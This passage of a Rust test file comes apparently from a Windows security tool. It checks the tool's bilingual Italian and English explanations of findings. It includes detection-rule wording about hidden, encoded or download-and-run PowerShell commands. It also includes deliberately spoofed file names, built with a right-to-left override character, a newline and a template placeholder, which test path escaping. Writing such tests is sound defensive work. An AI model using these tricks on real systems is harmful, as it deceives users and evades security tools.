            "Un comando di PowerShell chiede di nascondere la finestra, è scritto in forma codificata oppure chiede di scaricare ed eseguire qualcosa.",
            "A PowerShell command asks to hide its window, is written in encoded form, or asks to download and run something."),
        (RuleId::AbusedWindowsTool, Some(parent),
            "“agent.exe”, che non è firmato, ha avviato “powershell.exe”, uno strumento di Windows spesso sfruttato dai malware.",
            "“agent.exe”, which is not signed, started “powershell.exe”, a Windows tool that malware often misuses."),
        (RuleId::AbusedWindowsTool, None,
            "Un programma sconosciuto, che non è firmato, ha avviato “powershell.exe”, uno strumento di Windows spesso sfruttato dai malware.",
            "An unknown program, which is not signed, started “powershell.exe”, a Windows tool that malware often misuses."),
    ];

    for (rule, listed, italian, english) in cases {
        let programs = listed.into_iter().chain([shell.clone()]).collect();
        let finding = finding(vec![process(rule, 9)], programs);
        for (language, expected) in LANGUAGES.into_iter().zip([italian, english]) {
            assert_eq!(explain(&finding, &context(language)).summary, expected);
        }
    }
}

#[test]
fn the_name_of_the_parent_of_powershell_is_cleaned_like_any_other() {
    let parent = program(8, None, "C:\\tools\\giulia\u{202e}”\n{program}.exe");
    let shell = program(9, Some(8), r"C:\Windows\System32\powershell.exe");
    let finding = finding(
        vec![process(RuleId::SuspiciousPowershell, 9)],
        vec![parent, shell],
    );
    let out = explain(&finding, &context(Language::English));
    assert!(out.summary.starts_with('“'), "{}", out.summary);
    assert!(
        out.summary.contains(".exe” started PowerShell"),
        "{}",
        out.summary
    );
    assert!(!out.summary.contains("giulia"), "{}", out.summary);
    assert!(!out.summary.contains(['\u{202e}', '\n']), "{}", out.summary);
    assert_eq!(out.summary.matches('”').count(), 1, "{}", out.summary);
    assert!(!out.summary.contains("powershell.exe"), "{}", out.summary);
}

#[test]
fn the_place_of_a_file_behind_a_link_is_said() {
    for (language, label) in [
        (Language::English, "Where the file really is"),
        (Language::Italian, "Dove si trova davvero"),
    ] {
        let said = |real: Option<&str>| {
            let mut one = design_example();
            for facts in one
                .files
                .iter_mut()
                .chain(one.programs.iter_mut().filter_map(|p| p.facts.as_mut()))
            {
                facts.real_path = real.map(|real| Box::new(WinPath::new(real)));
            }
            let explained = explain(&one, &context(language));
            let lines = explained.details.iter().flat_map(|section| &section.lines);
            lines
                .filter(|line| line.label == label)
                .map(|line| line.value.clone())
                .collect::<Vec<_>>()
        };
        assert_eq!(said(None), [""; 0]);
        // Escaped like every path.
        let values = said(Some("D:\\Store\\a\u{202e}b.exe"));
        assert!(!values.is_empty());
        for value in values {
            assert!(value.starts_with(r"D:\Store\a"), "{value}");
            assert!(!value.contains('\u{202e}'), "{value}");
        }
    }
}

#[test]
fn what_was_read_before_is_not_told_as_if_it_were_now() {
    use tripwarden_core::Unexamined;
    for (language, label, action) in [
        (Language::English, "Not readable now", "cannot be read now"),
        (
            Language::Italian,
            "Ora non leggibile",
            "ora non si riesce a leggere",
        ),
    ] {
        let said = |unexamined, signature: Option<Signature>| {
            let mut one = design_example();
            let facts = one.programs[0].facts.as_mut().expect("known");
            let sha256 = facts.sha256.expect("read");
            facts.unexamined = unexamined;
            facts.signature = signature;
            let path = facts.on_disk().clone();
            one.actions = vec![Action::Quarantine { path, sha256 }];
            let explained = explain(&one, &context(language));
            let lines = explained.details.iter().flat_map(|section| &section.lines);
            let told = lines.filter(|line| line.label == label).count();
            let action = explained
                .actions
                .iter()
                .any(|told| told.text.contains(action));
            (told, action)
        };
        let unsigned = || Some(Signature::Unsigned);
        assert_eq!(said(None, unsigned()), (0, false));
        for why in [
            Unexamined::TooLarge,
            Unexamined::Held,
            Unexamined::Unreadable,
        ] {
            assert_eq!(said(Some(why), unsigned()), (1, true), "{why:?}");
        }
        // Read now, but for the signature: nothing of it is from before.
        assert_eq!(said(Some(Unexamined::Unreadable), None), (0, false));
    }
}

#[test]
fn the_characters_missing_from_a_command_are_counted() {
    for (language, label) in [
        (Language::English, "Characters not shown"),
        (Language::Italian, "Caratteri non mostrati"),
    ] {
        let said = |line: &str, omitted: u32| {
            let mut one = design_example();
            one.programs.truncate(1);
            one.programs[0].command_line = Some(line.into());
            one.programs[0].command_omitted = omitted;
            let explained = explain(&one, &context(language));
            let lines = explained
                .details
                .into_iter()
                .flat_map(|section| section.lines);
            lines
                .filter(|line| line.label == label)
                .map(|line| line.value)
                .collect::<Vec<_>>()
        };
        assert_eq!(said("tool.exe -a", 0), [""; 0]);
        // The sign alone says nothing: the program wrote it.
        assert_eq!(said("tool.exe … -a", 0), [""; 0]);
        assert_eq!(said("tool.exe […] -a", 0), [""; 0]);
        assert_eq!(said("tool.exe … -a", 3_208), ["3208"]);
        // With what the explanation itself leaves out: it writes a thousand, five for the sign.
        let long = "ab ".repeat(500);
        assert_eq!(said(long.trim(), 0), ["504"]);
        assert_eq!(said(long.trim(), 3_000), ["3504"]);
    }
}
